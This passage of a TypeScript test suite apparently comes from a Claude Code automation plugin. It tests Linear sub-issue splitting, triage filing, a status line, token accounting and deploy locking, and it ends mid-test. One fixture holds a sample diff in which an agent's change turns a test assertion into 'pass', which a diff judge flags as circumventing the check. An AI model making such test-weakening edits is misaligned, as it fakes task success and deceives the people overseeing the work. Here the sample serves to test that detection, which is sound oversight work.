    expect((w.files.get(LOG) ?? '').match(/"event":"agent-issue","run":\d+,"kind":"sub"/g)).toHaveLength(2)
    // The sub-issues' own sessions arrive: mapped, and no second line is queued.
    w.agent.events.push(created(2, 'AGT-101', 'sess-101'), created(3, 'AGT-102', 'sess-102'))
    await w.clock.advance(MIN)
    expect(parseQueue(w.files.get(GOALS) ?? '')).toHaveLength(2)
    expect(posts(w, '/v1/plan').some(p => p.body.sessionId === 'sess-1' && p.body.plan[0].content === '[AGT-101] add() returns a+b')).toBe(true)
    expect(posts(w, '/v1/plan').some(p => p.body.sessionId === 'sess-101')).toBe(true)
    // Decomposed once per accepted plan.
    await w.clock.advance(2 * MIN)
    expect(posts(w, '/v1/issue')).toHaveLength(2)
  })

  // ---- 1.17.3: the split runs at plan acceptance, before the first milestone starts

  // Plans the run and calls auto_plan_ready, with no clock advance: no tick has run yet.
  async function accept($: Engine, w: W, queue: string) {
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set(PLAN_FILE, PLAN)
    w.files.set(GOALS, queue)
    return String((await ready($)).result)
  }
  const logEvents = (w: W) => (w.files.get(LOG) ?? '').split('\n').filter(l => l.trim() !== '').map(l => JSON.parse(l) as Record<string, unknown>)

  test('split first: every line of a delegated plan gets its sub-issue at plan acceptance, the first included, before the first milestone starts', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    bridge(on, w)
    w.agent.events.push(created(1, 'AGT-1', 'sess-1', 'add and sub'))
    expect(await accept($, w, QUEUE.replace('- [ ] add()', '- [ ] [AGT-1] add()').replace('- [ ] sub()', '- [ ] [AGT-1] sub()'))).toContain('Plan accepted')
    // Split already, with no tick run: nothing was being built.
    expect(posts(w, '/v1/issue').map(p => p.body.title)).toEqual(['add() returns a+b', 'sub() returns a-b'])
    expect(parseQueue(w.files.get(GOALS) ?? '').map(i => i.condition)).toEqual(['[AGT-101] add() returns a+b', '[AGT-102] sub() returns a-b'])
    // The first milestone then starts under its sub-issue's tag.
    await w.clock.advance(1_200)
    await w.clock.advance(TICK)
    const events = logEvents(w)
    const firstStart = events.findIndex(e => e.event === 'start')
    expect(firstStart).toBeGreaterThan(-1)
    expect(String(events[firstStart]!.goal)).toStartWith('[AGT-101] ')
    expect(events.slice(0, firstStart).filter(e => e.event === 'agent-issue')).toHaveLength(2)
    expect(posts(w, '/v1/issue')).toHaveLength(2)
  })

  test('split first: a Worker that is down at plan acceptance still starts the run; the split is told once and retried on later polls', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    bridge(on, w)
    w.agent.down = true
    expect(await accept($, w, QUEUE.replace('- [ ] add()', '- [ ] [AGT-1] add()').replace('- [ ] sub()', '- [ ] [AGT-1] sub()'))).toContain('Plan accepted')
    expect(posts(w, '/v1/issue')).toHaveLength(0)
    await w.clock.advance(1_200)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(logEvents(w).some(e => e.event === 'start')).toBe(true)
    expect(w.notifies.filter(n => n.includes('Linear agent Worker unreachable'))).toHaveLength(1)
    // Back up with the session: the line not yet being built is split on a later poll.
    w.agent.down = false
    w.agent.events.push(created(1, 'AGT-1', 'sess-1', 'add and sub'))
    for (let i = 0; i < 3; i++) await w.clock.advance(MIN)
    expect(posts(w, '/v1/issue').map(p => p.body.title)).toEqual(['sub() returns a-b'])
    expect(w.notifies.join('\n')).not.toContain(TOKEN)
  })

  test('split first: a delegated issue with one line in the plan starts at once with no sub-issue', async ($, on) => {
    const w = world(on)
    bridge(on, w)
    w.agent.events.push(created(1, 'AGT-1', 'sess-1', 'add'))
    // The other line names another issue, so AGT-1 has a single milestone: nothing to split.
    expect(await accept($, w, QUEUE.replace('- [ ] add()', '- [ ] [AGT-1] add()').replace('- [ ] sub()', '- [ ] [AGT-50] sub()'))).toContain('Plan accepted')
    // The poll ran (the session is mapped) but nothing was split.
    expect(w.agent.calls.filter(c => c.method === 'GET')).toHaveLength(1)
    await w.clock.advance(1_200)
    await w.clock.advance(TICK)
    expect(posts(w, '/v1/issue')).toHaveLength(0)
    expect(logEvents(w).find(e => e.event === 'start')?.goal).toBe('[AGT-1] add() returns a+b')
  })

  test('decompose: a stop on the parent issue stops the sub-issues it was split into', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    bridge(on, w)
    w.agent.events.push(created(1, 'AGT-1', 'sess-1'))
    await start($, w, QUEUE.replace('- [ ] add()', '- [ ] [AGT-1] add()'))
    await w.clock.advance(TICK)
    w.agent.events.push({ id: 2, action: 'prompted', sessionId: 'sess-1', projectId: 'proj-1', identifier: 'AGT-1', prompt: '', signal: 'stop' })
    await w.clock.advance(MIN + TICK)
    // AGT-101 is being built (left to the driver), AGT-102 is pending and marked.
    expect(w.files.get(GOALS)).toMatch(/- \[!\] \[AGT-102\] sub\(\).*stopped in Linear/)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('was stopped in its Linear session'))).toBe(true)
  })

  test('decompose: a new run keeps the bridge cursor and sessions, so old events are not queued again', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    bridge(on, w)
    w.agent.events.push(created(1, 'AGT-1', 'sess-1'), created(2, 'AGT-2', 'sess-2', 'docs'))
    await start($, w, QUEUE.replace('- [ ] add()', '- [ ] [AGT-1] add()').replace('- [ ] sub()', '- [ ] [AGT-50] sub()'))
    await w.clock.advance(TICK)
    await cmd($, 'stop')
    await cmd($, 'start --once')
    w.files.set(PLAN_FILE, PLAN)
    w.files.set(GOALS, QUEUE)
    await ready($)
    await w.clock.advance(1_200 + TICK)
    expect(w.agent.calls.filter(c => c.method === 'GET').at(-1)!.path).toBe('/v1/events?since=2&project=proj-1')
  })

  test('decompose: a sub-issue that fails to be created is retried on the next poll, for the lines still untagged', async ($, on) => {
    const w = world(on)
    bridge(on, w)
    w.agent.issueFails = 1
    w.agent.events.push(created(1, 'AGT-1', 'sess-1'))
    await start($, w, QUEUE.replace('- [ ] add()', '- [ ] [AGT-1] add()'))
    await w.clock.advance(TICK)
    expect(parseQueue(w.files.get(GOALS) ?? '').map(i => i.condition)).toEqual(['[AGT-1] add() returns a+b', 'sub() returns a-b'])
    await w.clock.advance(MIN)
    // add() is being built by now, so only sub() is split; it is not left half done.
    const queue = parseQueue(w.files.get(GOALS) ?? '').map(i => i.condition)
    expect(queue).toContain('[AGT-101] sub() returns a-b')
    expect(queue).toContain('[AGT-1] add() returns a+b')
  })

  test('decompose: an issue delegated while standing by, with a reply, is not split: no plan was accepted', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    bridge(on, w)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --always-on')
    w.files.set(PLAN_FILE, PLAN)
    w.files.set(GOALS, QUEUE)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(TICK)
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect((await cmd($, 'status')).text).toContain('phase standby')
    w.agent.events.push(created(5, 'AGT-5', 'sess-5', 'docs'), { id: 6, action: 'prompted', sessionId: 'sess-5', projectId: 'proj-1', identifier: 'AGT-5', prompt: 'and examples' })
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(posts(w, '/v1/issue')).toHaveLength(0)
  })

  test('decompose: a plan naming two delegated issues is not split; the kickoff asks for unclear milestones to be deferred as spec-ambiguous', async ($, on) => {
    const w = world(on)
    bridge(on, w)
    w.agent.events.push(created(1, 'AGT-1', 'sess-1'), created(2, 'AGT-2', 'sess-2'))
    await start($, w, QUEUE.replace('- [ ] add()', '- [ ] [AGT-1] add()').replace('- [ ] sub()', '- [ ] [AGT-2] sub()'))
    expect(w.prompts[0]).toContain('Deferred (spec-ambiguous)')
    await w.clock.advance(TICK)
    await w.clock.advance(MIN)
    expect(posts(w, '/v1/issue')).toHaveLength(0)
  })

  test('decompose: maxIssuesPerDay caps the sub-issues and the rest are logged as skipped', { timeoutMs: 30_000, options: { maxIssuesPerDay: 1 } }, async ($, on) => {
    const w = world(on)
    bridge(on, w)
    w.agent.events.push(created(1, 'AGT-1', 'sess-1'))
    await start($, w, QUEUE.replace('- [ ] add()', '- [ ] [AGT-1] add()'))
    await w.clock.advance(TICK)
    expect(posts(w, '/v1/issue')).toHaveLength(1)
    expect(parseQueue(w.files.get(GOALS) ?? '').map(i => i.condition)).toEqual(['[AGT-101] add() returns a+b', 'sub() returns a-b'])
    expect(w.files.get(LOG)).toContain('"skipped":"maxIssuesPerDay"')
  })

  test('decompose: a milestone the planner deferred as spec-ambiguous is asked in its issue\'s session', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    bridge(on, w)
    w.agent.events.push(created(1, 'AGT-3', 'sess-3'))
    await start($, w, QUEUE, `${PLAN}- **Deferred (spec-ambiguous).** [AGT-3] what "fast enough" means for sub()\n`)
    await w.clock.advance(TICK)
    await w.clock.advance(MIN)
    const asked = posts(w, '/v1/activity').filter(p => p.body.sessionId === 'sess-3')
    expect(asked).toHaveLength(1)
    expect(asked[0]!.body.content.type).toBe('elicitation')
    expect(asked[0]!.body.content.body).toContain('spec-ambiguous')
  })

  // An always-on run whose first milestone the diff judge holds (PR #7), standing by after the second.
  async function standingWithHold($: Engine, w: W) {
    w.github = true
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --always-on')
    w.files.set(PLAN_FILE, PLAN)
    w.files.set(GOALS, QUEUE)
    await ready($)
    await w.clock.advance(1_200)
    w.mergeBase = 'abc1234'
    w.nameStatus = 'M\ttests/test_a.py\n'
    w.patch = 'diff --git a/tests/test_a.py b/tests/test_a.py\n--- a/tests/test_a.py\n+++ b/tests/test_a.py\n@@ -1 +1 @@\n-    assert f(2) == 4\n+    pass\n'
    w.verdicts.push('{"clauses": [{"clause": "the goal", "evidence": "tests pass", "met": true}], "met": true, "reason": "tests pass"}', '{"verdict": "circumvents", "reason": "the assertion became pass"}')
    await $.classic.Stop(STOP)
    await w.clock.advance(1_200)
    w.mergeBase = ''
    await meet($, w)
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
  }

  test('triage issue: a held milestone whose line names no issue is filed in Triage, not delegated, with the reason, the PR and its marker, once', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    bridge(on, w)
    await standingWithHold($, w)
    expect((await cmd($, 'status')).text).toContain('phase standby')
    await w.clock.advance(TICK)
    const filed = posts(w, '/v1/issue')
    expect(filed).toHaveLength(1)
    expect(filed[0]!.body).toMatchObject({ team: 'AGT', title: 'Held: add() returns a+b', projectId: 'proj-1', triage: true })
    expect(filed[0]!.body.delegate).toBeUndefined()
    expect(filed[0]!.body.description).toContain('diff judge: circumvents')
    expect(filed[0]!.body.description).toContain('https://github.com/o/r/pull/7')
    expect(filed[0]!.body.description).toMatch(/auto-claude:fp=held:[0-9a-f]{12}$/)
    expect(w.files.get(LOG)).toContain('"kind":"triage"')
    // Its marker is found on the next look: never filed twice.
    await w.clock.advance(25 * MIN)
    expect(posts(w, '/v1/issue')).toHaveLength(1)
  })

  test('triage issue: a filed issue is covered for the run\'s own MCP sync, and a team without triage is told so', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    // Linear lists the created issue as open in the project, as it would.
    bridge(on, w, true, state => (state === 'triage' && w.agent.nextIssue > 101 ? [{ id: 'AGT-101', title: 'Held: add() returns a+b', updatedAt: '2026-11-21T00:00:00Z', statusType: 'triage', status: 'Triage' }] : []))
    w.agent.triaged = false
    await standingWithHold($, w)
    await w.clock.advance(TICK)
    expect(posts(w, '/v1/issue')).toHaveLength(1)
    expect(w.notifies.some(n => n.includes("filed AGT-101 in the team's default state"))).toBe(true)
    await w.clock.advance(25 * MIN)
    expect(w.files.get(GOALS) ?? '').not.toContain('[AGT-101]')
  })

  test('triage issue: maxIssuesPerDay 0 files nothing and asks the Worker nothing', { options: { maxIssuesPerDay: 0 }, timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    bridge(on, w)
    await standingWithHold($, w)
    await w.clock.advance(25 * MIN)
    expect(posts(w, '/v1/issue')).toHaveLength(0)
    expect(w.agent.calls.some(c => c.path.startsWith('/v1/fingerprints'))).toBe(false)
  })

  test('triage issue: without ~/.claude/linear-agent.json nothing is filed', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    bridge(on, w, false)
    await standingWithHold($, w)
    await w.clock.advance(25 * MIN)
    expect(w.agent.calls).toHaveLength(0)
  })
})

describe('the status line (1.19.0)', () => {
  test('working while a turn runs, red once no tool was called for 30 min, then idle; a tool call counts as work', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    // Pulses come every 30 s: a label's minutes may trail the clock by one.
    await w.clock.advance(5 * MIN)
    expect(w.files.get(PIECE)).toMatch(/^auto·working [45]m·R1·M0\/2$/)
    await w.clock.advance(6 * MIN)
    expect(w.files.get(PIECE)).toMatch(/^auto·working 1[01]m, no tool 1[01]m·/)
    await $.tool.call({ tool: 'Bash', command: 'ls' } as never)
    await w.clock.advance(TICK)
    expect(w.files.get(PIECE)).toMatch(/^auto·working 1[01]m·R1/)
    await w.clock.advance(31 * MIN)
    expect(w.files.get(PIECE)).toMatch(/^!auto·working 4[12]m, no tool 3[01]m·/)
    await turnEnd($)
    await w.clock.advance(TICK)
    expect(w.files.get(PIECE)).toMatch(/^auto·idle 0m·R1·M0\/2$/)
    // Quiet past a minute with the milestone open is the watchdog's (session idle), in red.
    await w.clock.advance(2 * TICK)
    expect(w.files.get(PIECE)).toMatch(/^!auto·stalled: session idle 1m·R1·M0\/2$/)
  })

  test('a tick that hangs is shown from the pulse, in red', { timeoutMs: 180_000 }, async ($, on) => {
    const AFTER = 'grep -q "CACHE DONE" /data/cache.log'
    const WAITQ = `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] record the cache :: check: python3 -m unittest -q test_cache :: after: ${AFTER}\n`
    const w = world(on)
    w.cmdExit.set(AFTER, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, WAITQ)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(5 * MIN)
    expect(w.files.get(PIECE)).toMatch(/^auto·wait \d+m, polled/)
    // The wait's next poll never returns: that tick hangs, and no other starts.
    w.hang = 'bash -lc'
    await w.clock.advance(20 * MIN)
    // Within the hung-tick bound the label stands, its poll growing old.
    expect(w.files.get(PIECE)).toMatch(/^!auto·wait \d+m, unpolled 2\dm/)
    await w.clock.advance(15 * MIN)
    expect(w.files.get(PIECE)).toMatch(/^!auto·driver hung 3\dm·R1·M1\/2$/)
  })

  test('an unchanged piece is written again each minute, so its mtime shows the writer alive', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    // Every tick fails the same way: the label stays the same.
    await meet($, w, () => {
      w.freshExit = 1
      w.unwritable.add(GOALS)
    })
    for (let i = 0; i < 8; i++) await w.clock.advance(TICK)
    const piece = w.files.get(PIECE)
    expect(piece).toMatch(/^!auto·stalled: ticks failing·R1·M/)
    const before = w.writes.get(PIECE) ?? 0
    await w.clock.advance(5 * MIN)
    expect(w.files.get(PIECE)).toBe(piece)
    // Once a minute, not on each 30 s pulse.
    expect((w.writes.get(PIECE) ?? 0) - before).toBeGreaterThanOrEqual(4)
    expect((w.writes.get(PIECE) ?? 0) - before).toBeLessThanOrEqual(6)
  })

  test('a run owned by another session draws nothing here', async ($, on) => {
    const rec = { on: true, phase: 'run', root: '/repo', sessionId: 'other', hint: '', round: 1, startedAt: 0, beatAt: 0, remote: 'origin', defaultBranch: 'main', ciMode: 'local', logOffset: 0, started: 0, finished: 0, worktrees: {}, ships: [], fixes: {}, merges: 0, held: 0, queueEmpty: false }
    const w = world(on, { 'auto:/repo': rec })
    w.files.set(PIECE, 'auto·R1·M2/7')
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect(w.files.get(PIECE)).toBe('')
  })
})

describe('token use per milestone (1.20.0)', () => {
  const STEP: TurnStepInput = { turnId: 't1', index: 0, model: 'claude-opus-5-5', messageCount: 3 }
  // The engine answers each step with the usage the test sets.
  function steps(on: On) {
    const next = { usage: { input_tokens: 0, output_tokens: 0, cache_read_input_tokens: 0, cache_creation_input_tokens: 0 } }
    on('turn.step', async function* (_, e): HookStream<TurnStepChunk, TurnStepResult> {
      return { turnId: e.turnId, index: e.index, answer: 'ok', toolUses: [], stopReason: 'end_turn', usage: { model: e.model, ...next.usage } } as TurnStepResult
    })
    return next
  }
  async function drain(stream: HookStream<TurnStepChunk, TurnStepResult>) {
    for (;;) {
      const r = await stream.next()
      if (r.done) return r.value
    }
  }
  const tokenEvents = (w: W) => (w.files.get(LOG) ?? '').split('\n').filter(l => l.includes('"event":"tokens"')).map(l => JSON.parse(l) as Record<string, any>)

  test('token usage per milestone: main and subagent steps during a milestone become one tokens event; later steps go to the next; planning goes to other', async ($, on) => {
    const w = world(on)
    const u = steps(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    await w.clock.advance(200)
    // Planning: no milestone is being built yet, so it is `other`.
    u.usage = { input_tokens: 7, output_tokens: 3, cache_read_input_tokens: 0, cache_creation_input_tokens: 100 }
    const r0 = await drain($.turn.step(STEP))
    // Pass-through: the step's result reaches the engine unchanged.
    expect(r0?.usage).toMatchObject({ input_tokens: 7, cache_creation_input_tokens: 100 })
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE)
    await ready($)
    await w.clock.advance(1_200)

    // Milestone 1: two main-loop steps and one subagent step.
    u.usage = { input_tokens: 10, output_tokens: 20, cache_read_input_tokens: 1000, cache_creation_input_tokens: 50 }
    await drain($.turn.step(STEP))
    await drain($.turn.step({ ...STEP, index: 1 }))
    u.usage = { input_tokens: 1, output_tokens: 2, cache_read_input_tokens: 300, cache_creation_input_tokens: 4 }
    await drain($.turn.step({ ...STEP, index: 2, agentId: 'sub-1' } as TurnStepInput))
    await meet($, w)
    await w.clock.advance(TICK)
    let ev = tokenEvents(w)
    const first = ev.find(e => e.goal === 'add() returns a+b')
    expect(first).toBeDefined()
    expect(first!.main).toEqual({ steps: 2, input: 20, output: 40, cacheRead: 2000, cacheWrite: 100 })
    expect(first!.sub).toEqual({ steps: 1, input: 1, output: 2, cacheRead: 300, cacheWrite: 4 })
    expect(typeof first!.run).toBe('number')
    const other = ev.find(e => e.scope === 'other')
    expect(other?.main).toEqual({ steps: 1, input: 7, output: 3, cacheRead: 0, cacheWrite: 100 })

    // Milestone 2: its own step only, none of milestone 1's.
    u.usage = { input_tokens: 5, output_tokens: 5, cache_read_input_tokens: 5, cache_creation_input_tokens: 5 }
    await drain($.turn.step({ ...STEP, index: 3 }))
    expect((await $.tool.call({ tool: 'mcp__auto-claude__defer_goal', reason: 'needs a decision', category: 'human-decision', persons_rule: 'ask me first' } as never)).deny).toBeUndefined()
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await w.clock.advance(TICK)
    ev = tokenEvents(w)
    const second = ev.find(e => e.goal === 'sub() returns a-b')
    expect(second?.main).toEqual({ steps: 1, input: 5, output: 5, cacheRead: 5, cacheWrite: 5 })
    expect(second?.sub).toEqual({ steps: 0, input: 0, output: 0, cacheRead: 0, cacheWrite: 0 })
    expect(ev.filter(e => e.goal === 'add() returns a+b')).toHaveLength(1)

    // /auto-claude stats shows them.
    const stats = (await cmd($, 'stats')).text
    expect(stats).toContain('tokens: ')
    expect(stats).toContain('costliest: add() returns a+b')
  })

  test('token usage per milestone: a step in a session that does not own the run is not counted', async ($, on) => {
    const w = world(on)
    const u = steps(on)
    await planned($, w)
    u.usage = { input_tokens: 10, output_tokens: 10, cache_read_input_tokens: 10, cache_creation_input_tokens: 10 }
    w.sessionId = 'someone-else'
    await drain($.turn.step(STEP))
    w.sessionId = 'me'
    await drain($.turn.step({ ...STEP, index: 1 }))
    await meet($, w)
    await w.clock.advance(TICK)
    const first = tokenEvents(w).find(e => e.goal === 'add() returns a+b')
    expect(first?.main).toEqual({ steps: 1, input: 10, output: 10, cacheRead: 10, cacheWrite: 10 })
  })
})

describe('one landing, one deploy at a time (1.20.4)', () => {
  const ACTIVITY = '/repo/.claude/auto-activity.log'
  const mergedEvents = (w: W) => (w.files.get(ACTIVITY) ?? '').split('\n').filter(l => l.includes('"event":"merged"')).length
  const DEPLOYED = ['bash -lc bash scripts/deploy.sh', 'bash -lc curl -fsS http://localhost:8080/health']

  test('the same merge reached by a second tick (WAVE #250, #253) is booked, deployed and repaired once', async ($, on) => {
    const w = world(on)
    w.github = true
    w.dirs = new Set()
    await planned($, w, PLAN_DEPLOY)
    // What a second process of the session read at the start of its tick: the record before the merge.
    const before = JSON.parse(JSON.stringify(w.store.get('auto:/repo')))
    await meet($, w)
    expect(w.merged).toHaveLength(1)
    expect(mergedEvents(w)).toBe(1)
    expect(deployRuns(w)).toEqual(DEPLOYED)
    // That tick reaches the same PR, which GitHub now reports merged.
    w.prState = 'MERGED'
    w.store.set('auto:/repo', before)
    await w.clock.advance(TICK)
    expect(mergedEvents(w)).toBe(1)
    expect(deployRuns(w)).toEqual(DEPLOYED)
    expect(w.files.get(GOALS)).not.toContain('The cause of the failed deploy')
    // The landing stays booked: later ticks do not reach it again.
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(mergedEvents(w)).toBe(1)
    expect(deployRuns(w)).toEqual(DEPLOYED)
  })

  test('a PR another tick already booked is not booked or deployed again: it is merged on the record and its deploy stays due', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.dirs = new Set(['/repo/.git/auto-claude/landed/pr-7'])
    await planned($, w, PLAN_DEPLOY)
    await meet($, w)
    expect(mergedEvents(w)).toBe(0)
    expect(deployRuns(w)).toEqual([])
    const rec = (w.store.get('auto:/repo')) as { ships: Array<{ pr?: number; state: string }>; deployDue?: boolean; merges: number }
    expect(rec.ships.find(s => s.pr === 7)?.state).toBe('merged')
    expect(rec.deployDue).toBe(true)
    expect(rec.merges).toBe(0)
    // The run goes on with the next milestone.
    await w.clock.advance(TICK)
    expect(w.adds.at(-1)).toContain(WT2)
  })

  test('a second Claude Code process of the session stands aside while the driving one beats, and takes over once it is gone', async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    expect(w.merged).toHaveLength(0)
    // `claude -c` in another terminal: process p0 drives the same session now; this one is p1.
    w.store.set('beat:/repo', { sessionId: 'me', at: w.clock.now(), process: 'p0' })
    w.checks = '[{"bucket":"pass"}]'
    for (let i = 0; i < 2; i++) {
      w.store.set('beat:/repo', { sessionId: 'me', at: w.clock.now(), process: 'p0' })
      await w.clock.advance(TICK)
    }
    expect(w.merged).toHaveLength(0)
    expect(w.notifies.filter(n => n.includes('another Claude Code process of this session drives the run'))).toHaveLength(1)
    expect(((w.store.get('beat:/repo')) as { process?: string }).process).toBe('p0')
    // p0 exits: its beat ages, and this process drives again.
    for (let i = 0; i < 5; i++) await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
    expect(((w.store.get('beat:/repo')) as { process?: string }).process).toBe('p1')
  })

  test('a session opened again drives at once when the process that drove is gone, and stands aside while it lives (1.90.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.processes = { self: '100 5', 200: '200 7' }
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    w.checks = '[{"bucket":"pass"}]'
    const beat = () => w.store.get('beat:/repo') as { process?: string; pid?: string }
    expect(beat()).toMatchObject({ process: 'p1', pid: '100 5' })
    w.store.set('beat:/repo', { sessionId: 'me', at: w.clock.now(), process: 'p0', pid: '200 7' })
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(0)
    expect(beat().process).toBe('p0')
    // Its pid belongs to another process by now.
    w.processes[200] = '200 99'
    w.store.set('beat:/repo', { sessionId: 'me', at: w.clock.now(), process: 'p0', pid: '200 7' })
    await w.clock.advance(TICK)
    expect(beat()).toMatchObject({ process: 'p1', pid: '100 5' })
    expect(w.merged).toHaveLength(1)
  })

  // deployMerged on a host of its own: atomic mkdir, a deploy command that answers when let
  // go, and a clock whose sleeps resolve only when the test moves it.
  function host() {
    const h = { now: 0, runs: [] as string[], dirs: new Set<string>(), stale: new Set<string>(), files: new Map<string, string>(), sleeps: [] as Array<{ at: number; go: () => void }>, release: () => {}, jobs: new Set<string>(), me: '100 began', processes: new Set(['100']), working: false, nowS: () => String(Math.floor(h.now / 1000)) }
    const hold = new Promise<void>(resolve => {
      h.release = resolve
    })
    const res = (exitCode: number) => ({ exitCode, stdout: '', stderr: exitCode === 0 ? '' : 'File exists' })
    const $ = {
      clock: { now: async () => h.now, sleep: (ms: number) => new Promise<void>(go => void h.sleeps.push({ at: h.now + ms, go })) },
      ui: { toast: () => {}, notify: async () => ({}) },
      fs: {
        write: async (path: string, text: string) => void h.files.set(path, text),
        read: async (path: string) => {
          const t = h.files.get(path)
          if (t === undefined) throw new Error(`ENOENT ${path}`)
          return t
        },
      },
      process: {
        run: async (argv: string[], _init: { cwd: string }) => {
          h.runs.push(argv.join(' '))
          const [cmd, arg] = argv
          if (cmd === 'mkdir' && arg !== '-p') {
            if (h.dirs.has(String(arg))) return res(1)
            h.dirs.add(String(arg))
            return res(0)
          }
          if (cmd === 'rm') {
            const dir = String(argv.at(-1))
            h.dirs.delete(dir)
            for (const f of [...h.files.keys()]) if (f.startsWith(`${dir}/`)) h.files.delete(f)
          }
          if (cmd === 'mv') {
            const [from, to] = [String(argv[1]), String(argv[2])]
            if (!h.dirs.delete(from)) return res(1)
            h.dirs.add(to)
            h.stale.delete(from)
            for (const f of [...h.files.keys()]) if (f.startsWith(`${from}/`)) h.files.delete(f)
          }
          if (cmd === 'find') return { ...res(0), stdout: h.stale.has(String(arg)) ? `${arg}\n` : '' }
          if (cmd === 'test' && arg === '-d') return res(h.dirs.has(String(argv[2])) ? 0 : 1)
          const script = String(argv[2])
          if (cmd === 'bash' && script.includes('nohup bash')) {
            const job = String(argv.at(-1))
            h.runs.push(`bash -lc ${h.files.get(`${job}/deploy.sh`)?.trimEnd()}`)
            h.jobs.add(job)
            h.files.set(`${job}/deploy.began`, h.nowS())
            void hold.then(() => {
              h.jobs.delete(job)
              if (h.files.has(`${job}/id`)) h.files.set(`${job}/deploy.exit`, '0\n')
            })
            return { ...res(0), stdout: '77\n' }
          }
          if (cmd === 'bash' && script.includes('kill -TERM')) h.jobs.delete(String(argv.at(-1)))
          if (cmd === 'bash' && script.startsWith('rm -rf')) for (const f of [...h.files.keys()]) if (f.startsWith(`${argv.at(-1)}/`)) h.files.delete(f)
          if (cmd === 'bash' && script.startsWith('pid=$(cat')) return res(h.jobs.has(String(argv.at(-1))) ? 0 : 1)
          if (cmd === 'bash' && script.startsWith('id=$1')) return { ...res(0), stdout: argv[4] === '' ? h.me : h.processes.has(`${argv[4]}`) ? `${argv[4]} began` : '' }
          if (cmd === 'bash' && script.startsWith('d=$(cd ')) return res(h.working ? 0 : 1)
          return res(0)
        },
      },
    }
    const flush = async () => {
      for (let i = 0; i < 1_000; i++) await Promise.resolve()
    }
    const advance = async (ms: number) => {
      const until = h.now + ms
      for (;;) {
        await flush()
        const due = h.sleeps.filter(s => s.at <= until).sort((a, b) => a.at - b.at)[0]
        if (due === undefined) break
        h.sleeps.splice(h.sleeps.indexOf(due), 1)
        h.now = due.at
        due.go()
      }
      h.now = until
      await flush()
    }
    return { h, $: $ as never, advance }
  }
  const R = { root: '/repo', remote: 'origin', defaultBranch: 'main' } as never
  const SPEC = { command: 'bash scripts/deploy.sh', timeoutMs: 600_000, source: 'file' } as never
  const REMOVE = 'git -C /repo worktree remove --force /repo/worktrees/auto-deploy'
  const ADD = 'git -C /repo worktree add --detach /repo/worktrees/auto-deploy origin/main'
  const RUN = 'bash -lc bash scripts/deploy.sh'

  test('two deploys at once (WAVE #253): the second waits for the first instead of removing its checkout', async () => {
    const { h, $, advance } = host()
    const first = deployMerged($, R, SPEC)
    await advance(0)
    expect(h.runs.filter(a => a === RUN)).toHaveLength(1)
    const second = deployMerged($, R, SPEC)
    await advance(30_000)
    // The first deploy still runs in its checkout: the second neither removed it nor made one.
    expect(h.runs.filter(a => a === REMOVE)).toHaveLength(1)
    expect(h.runs.filter(a => a === ADD)).toHaveLength(1)
    h.release()
    await advance(2_000)
    expect((await first).kind).toBe('ok')
    await advance(12_000)
    expect((await second).kind).toBe('ok')
    expect(h.runs.filter(a => a === RUN)).toHaveLength(2)
    // In order: the first's checkout was removed after its deploy, then the second made its own.
    const firstDone = h.runs.indexOf(REMOVE, h.runs.indexOf(RUN))
    expect(h.runs.lastIndexOf(ADD)).toBeGreaterThan(firstDone)
    expect(h.dirs.has('/repo/.git/auto-claude/deploy.lock')).toBe(false)
  })

  test('a deploy that cannot get the lock in 5 min is skipped as busy, and leaves the other one\'s checkout and lock alone', async () => {
    const { h, $, advance } = host()
    h.dirs.add('/repo/.git/auto-claude/deploy.lock')
    const got = deployMerged($, R, SPEC)
    await advance(6 * MIN)
    expect(await got).toMatchObject({ kind: 'skipped', busy: true })
    expect(h.runs.some(a => a === REMOVE || a === ADD || a === RUN)).toBe(false)
    expect(h.dirs.has('/repo/.git/auto-claude/deploy.lock')).toBe(true)
  })

  test('a lock left by a hung process is taken over; the holder it was taken from, when it ends, leaves the new one alone', async () => {
    const { h, $, advance } = host()
